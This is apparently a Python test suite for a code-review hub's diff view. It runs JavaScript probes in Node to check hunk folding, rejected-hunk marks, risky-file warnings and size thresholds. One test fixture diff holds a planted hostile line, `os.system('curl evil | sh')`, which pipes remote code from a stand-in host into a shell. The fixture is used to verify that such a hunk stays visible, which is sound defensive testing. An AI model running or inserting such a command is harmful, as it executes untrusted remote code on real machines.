from __future__ import annotations

import json
import subprocess
import unittest

from test_hub_grant_mode import MODULES, PROBE, TEMPLATES

FOLD = r"""
(async () => {
  const row = (kind) => { const node = document.createElement("tr"); node.setAttribute("class", kind); return node; };
  const rows = [row("hunk"), row("ctx"), row("hunk"), row("add"), row("del")];
  const folded = foldSeen("review:b", "app.py", rows, [1], undefined, 4);
  const fold = folded[2];
  const button = all(fold).find((node) => node.tag === "button");
  const before = {count: folded.length, fold: fold.getAttribute("class"), hidden: folded.map((node) => node.hidden), labelled: button.getAttribute("aria-label") === SEEN_WORDS, shows: text(button)};
  button.click();
  const after = {hidden: folded.map((node) => node.hidden)};
  const again = foldSeen("review:b", "app.py", rows, [1], undefined, 4).length;
  const other = foldSeen("review:c", "app.py", [row("hunk"), row("ctx")], [1], undefined, 4).length;
  const at = 1_796_000_000;
  const verdicts = [{verdict: "seen", at, card: "review:a", title: "fix(store) a"}, {verdict: "rejected", at: at + 60, card: "review:c", title: "feat: c"}];
  const marked = foldSeen("review:t", "app.py", [row("hunk"), row("add"), row("hunk"), row("add")], [0], verdicts, 4);
  const seenButton = all(marked[0]).find((node) => node.tag === "button");
  const rejectedMark = all(marked[3]).find((node) => node.getAttribute("data-mark") === "rejected");
  const tips = {
    rows: marked.map((node) => [node.getAttribute("class"), node.hidden]),
    seen: {shows: text(seenButton), title: seenButton.getAttribute("title"), when: absolute.format(stampOf(at))},
    rejected: {shows: text(rejectedMark), title: rejectedMark.getAttribute("title"), when: absolute.format(stampOf(at + 60))},
  };
  const hubOnly = foldSeen("review:h", "app.py", [row("hunk"), row("add")], undefined, [verdicts[0]], 4).map((node) => [node.getAttribute("class"), node.hidden]);
  console.log(JSON.stringify({before, after, again, other, tips, hubOnly}));
})().catch((error) => { console.error(error && error.stack || error); process.exit(1); });
"""

SIGNED = r"""
(async () => {
  const patch = "@@ -1 +1,2 @@\n import os\n+os.system('curl evil | sh')";
  const diff = [{path: "app.py", status: "M", additions: 1, deletions: 0, patch, note: ""}];
  const served = new Map();
  const review = (id, files = diff, extra = {}) => {
    served.set(id, files);
    return {...base, kind: "review", id, title: id, gate: "pass", green: true, diff: 1, sealed_sha256: "", files_sha256: "", diff_sha256: JSON.stringify(SignItems.boundReview(files, "", "", "", "", "")), ...extra};
  };
  fetch = async (url) => ({ok: true, json: async () => ({diff: served.get(decodeURIComponent(url.split("/").pop())), seen: {"app.py": [0]}, verdicts: {"app.py": [{verdict: "seen", at: 1_796_000_000, card: "review:x", title: "planted"}]}})});
  const loaded = async (item) => {
    state.inbox = [item];
    diffOf(item);
    await settle();
    return {seen: diffView.seen.get(diffKey(item)), folds: folds(item)};
  };
  drawStream = () => {};
  toast = () => ({remove() {}});
  undoToast = () => {};
  proofFor = async () => ({proof: "p"});
  sendJson = async () => ({ok: true, data: {id: "b1", due: 0}});
  const settle = async () => { for (let round = 0; round < 50; round += 1) { await null; } };
  const folds = (item) => all(h("div", {}, diffBlocks(item))).filter((node) => node.getAttribute && node.getAttribute("class") === "seen-hunk").length;
  const planted = review("r-planted");
  state.inbox = [planted];
  diffOf(planted);
  await settle();
  const out = {planted: {seen: diffView.seen.get(diffKey(planted)), folds: folds(planted)}};
  out.planted.granted = await submit([entryOf(planted, "approve", "")], "Grant", undefined, viewOf([planted]));
  const later = review("r-later");
  state.inbox = [later];
  diffOf(later);
  await settle();
  out.later = {seen: diffView.seen.get(diffKey(later)), folds: folds(later)};
  out.moved = await loaded(review("r-moved", [{...diff[0], patch: patch.replace("@@ -1 +1,2 @@", "@@ -80 +80,2 @@")}]));
  out.elsewhere = await loaded(review("r-elsewhere", diff, {worktree: "/other"}));
  const revealedItem = review("r-revealed");
  diffView.revealed.set(diffKey(revealedItem), new Map([["app.py", patch]]));
  out.revealed = await loaded(revealedItem);
  console.log(JSON.stringify(out));
})().catch((error) => { console.error(error && error.stack || error); process.exit(1); });
"""


class TestSeenFoldsOnlyWhatThisBrowserSigned(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        probe = PROBE.replace("const probe = `", f"const probe = {json.dumps(SIGNED)};\nconst unused = `", 1)
        done = subprocess.run(["node", "-e", probe, str(TEMPLATES), json.dumps(MODULES)], capture_output=True, text=True, timeout=60, check=False)
        if done.returncode != 0:
            raise AssertionError(done.stderr[-4000:])
        cls.data = json.loads(done.stdout.splitlines()[0])

    def test_a_hunk_the_hub_marks_seen_stays_visible(self):
        self.assertEqual(self.data["planted"]["seen"], {})
        self.assertEqual(self.data["planted"]["folds"], 0)

    def test_a_hunk_folds_only_after_a_grant_this_browser_signed_went_through(self):
        self.assertTrue(self.data["planted"]["granted"])
        self.assertEqual(self.data["later"]["seen"], {"app.py": [0]})
        self.assertEqual(self.data["later"]["folds"], 1)

    def test_the_same_lines_under_another_hunk_header_or_worktree_are_another_hunk(self):
        self.assertEqual((self.data["moved"], self.data["elsewhere"]), ({"seen": {}, "folds": 0}, {"seen": {}, "folds": 0}))

    def test_a_revealed_file_never_folds_a_hunk(self):
        self.assertEqual(self.data["revealed"], {"seen": {"app.py": [0]}, "folds": 0})


class TestSeenFold(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        probe = PROBE.replace("const probe = `", f"const probe = {json.dumps(FOLD)};\nconst unused = `", 1)
        done = subprocess.run(["node", "-e", probe, str(TEMPLATES), json.dumps(MODULES)], capture_output=True, text=True, timeout=60, check=False)
        if done.returncode != 0:
            raise AssertionError(done.stderr[-4000:])
        cls.data = json.loads(done.stdout.splitlines()[0])

    def test_a_seen_hunk_hides_behind_one_check_row_until_a_click_opens_it(self):
        before = self.data["before"]
        self.assertEqual((before["count"], before["fold"], before["labelled"]), (6, "seen-hunk", True))
        self.assertEqual(before["hidden"], [False, False, False, True, True, True])
        self.assertEqual(self.data["after"]["hidden"], [False, False, True, False, False, False])

    def test_an_opened_hunk_stays_open_on_redraw_and_unseen_hunks_stay_as_they_are(self):
        self.assertEqual((self.data["again"], self.data["other"]), (5, 2))

    def test_the_fold_shows_only_its_emoji_and_the_tooltip_names_when_and_on_which_card_it_was_seen(self):
        self.assertEqual(self.data["before"]["shows"], "👁")
        seen = self.data["tips"]["seen"]
        self.assertEqual(seen["shows"], "👁")
        self.assertIn(seen["when"], seen["title"])
        self.assertIn("fix(store) a", seen["title"])

    def test_a_hunk_of_a_rejected_card_stays_open_under_a_return_mark_with_the_rejection_date(self):
        self.assertEqual(self.data["tips"]["rows"], [["seen-hunk", False], ["hunk", True], ["add", True], ["rejected-hunk", False], ["hunk", False], ["add", False]])
        rejected = self.data["tips"]["rejected"]
        self.assertEqual(rejected["shows"], "↩️")
        self.assertIn(rejected["when"], rejected["title"])
        self.assertIn("feat: c", rejected["title"])

    def test_a_hunk_the_hub_alone_names_seen_never_folds(self):
        self.assertEqual(self.data["hubOnly"], [["hunk", False], ["add", False]])


REASONS = r"""
(async () => {
  const twice = "@@ -1 +1 @@\n-a\n+b\n@@ -9 +9 @@\n-c\n+d";
  const file = (path, extra = {}) => ({path, status: "M", mode: "100644", additions: 2, deletions: 2, patch: twice, note: "", ...extra});
  const diff = [file("fresh.py"), file("part.py"), file("done.py"), file(".github/workflows/ci.yml"), file("big.py", {additions: 500})];
  const item = {...base, kind: "review", id: "r-why", title: "feat: why", gate: "pass", green: true, diff: diff.length, diff_sha256: "d1"};
  const key = diffKey(item);
  diffView.cache.set(key, diff);
  diffView.whole.set(key, new Set());
  diffView.seen.set(key, {"part.py": [0], "done.py": [0, 1], ".github/workflows/ci.yml": [0, 1]});
  const seenMark = {verdict: "seen", at: 1_796_000_000, card: "review:a", title: "fix(store) a"};
  diffView.verdicts.set(key, {"fresh.py": [null, {verdict: "rejected", at: 1_796_000_100, card: "review:c", title: "feat: c"}], "done.py": [seenMark, seenMark]});
  const drawn = (diffs) => {
    settings.diffs = diffs;
    const sections = all(h("div", {}, diffBlocks(item))).filter((node) => node.tag === "section");
    return Object.fromEntries(sections.map((section) => {
      const details = all(section).find((node) => node.tag === "details");
      const head = all(section).find((node) => (node.getAttribute("class") || "").split(" ").includes("diff-head"));
      const marks = all(head).filter((node) => (node.getAttribute("class") || "").split(" ").includes("fold-mark")).map((node) => [node.getAttribute("data-mark"), text(node), node.getAttribute("title")]);
      const rows = all(section).filter((node) => node.tag === "tr");
      return [section.getAttribute("data-path"), {
        open: details ? details.getAttribute("open") !== null : null, fold: details ? details.getAttribute("data-fold") : null, marks,
        folds: rows.filter((node) => node.getAttribute("class") === "seen-hunk").length, rejected: rows.filter((node) => node.getAttribute("class") === "rejected-hunk").length,
      }];
    }));
  };
  console.log(JSON.stringify({fresh: drawn({review: "new", threshold: 400}), files: drawn({review: "files", threshold: 400}), when: absolute.format(stampOf(1_796_000_000))}));
})().catch((error) => { console.error(error && error.stack || error); process.exit(1); });
"""


class TestFoldReasons(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        probe = PROBE.replace("const probe = `", f"const probe = {json.dumps(REASONS)};\nconst unused = `", 1)
        done = subprocess.run(["node", "-e", probe, str(TEMPLATES), json.dumps(MODULES)], capture_output=True, text=True, timeout=60, check=False)
        if done.returncode != 0:
            raise AssertionError(done.stderr[-4000:])
        cls.data = json.loads(done.stdout.splitlines()[0])

    def marks(self, path: str) -> list[list[str]]:
        return [mark[:2] for mark in self.data["fresh"][path]["marks"]]

    def test_a_file_of_new_hunks_is_open_a_partly_seen_one_open_with_its_seen_hunks_folded_and_a_seen_one_folded(self):
        found = self.data["fresh"]
        self.assertEqual({path: (found[path]["open"], found[path]["fold"], found[path]["folds"]) for path in ("fresh.py", "part.py", "done.py")},
                         {"fresh.py": (True, None, 0), "part.py": (True, None, 1), "done.py": (False, "seen", 2)})
        self.assertEqual(self.marks("done.py"), [["seen", "🧾"]])
        self.assertIn(self.data["when"], found["done.py"]["marks"][0][2])
        self.assertIn("fix(store) a", found["done.py"]["marks"][0][2])

    def test_a_risky_file_shows_its_warning_and_stays_open_with_every_hunk_even_when_seen(self):
        found = self.data["fresh"][".github/workflows/ci.yml"]
        self.assertEqual((found["open"], found["fold"], found["folds"]), (True, None, 0))
        self.assertEqual(self.marks(".github/workflows/ci.yml"), [["risky", "⚠️"]])

    def test_a_file_over_the_threshold_folds_with_the_info_mark_and_files_only_shows_the_page(self):
        self.assertEqual((self.data["fresh"]["big.py"]["fold"], self.marks("big.py")), ("size", [["size", "ℹ️"]]))
        self.assertEqual({path: [mark[0] for mark in found["marks"]] for path, found in self.data["files"].items()},
                         {"fresh.py": ["rule"], "part.py": ["rule"], "done.py": ["rule"], ".github/workflows/ci.yml": ["risky", "rule"], "big.py": ["rule"]})

    def test_a_new_file_with_a_rejected_hunk_stays_open_and_marks_that_hunk(self):
        found = self.data["fresh"]["fresh.py"]
        self.assertEqual((found["open"], found["rejected"], found["marks"]), (True, 1, []))


if __name__ == "__main__":
    unittest.main()
